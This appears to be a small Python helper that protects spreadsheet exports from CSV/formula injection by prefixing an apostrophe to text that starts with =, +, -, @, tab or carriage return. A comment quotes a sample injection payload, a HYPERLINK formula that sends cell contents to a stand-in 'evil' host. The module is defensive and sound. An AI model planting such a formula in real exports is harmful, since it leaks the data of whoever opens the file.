"""Keeping user text inert in a spreadsheet export."""

from __future__ import annotations

# Excel and Sheets read a leading =, +, -, @, tab or CR as the start of a
# formula, and openpyxl goes further: it binds any multi-character string
# starting with "=" as a real formula cell rather than text. A name, note or
# description is whatever somebody typed, so an unescaped
# ``=HYPERLINK("https://evil/"&A2,"Open")`` runs on the machine of whoever opens
# the download. A leading apostrophe is the standard defusal: Excel strips it
# on display and keeps the value inert.
FORMULA_LEADERS = frozenset("=+-@\t\r")


def neutralize_formula(text: str) -> str:
    """*text*, prefixed with ``'`` if a spreadsheet would run it as a formula.

    For text cells only: a negative number also starts with ``-``.
    """
    return f"'{text}" if text[:1] in FORMULA_LEADERS else text
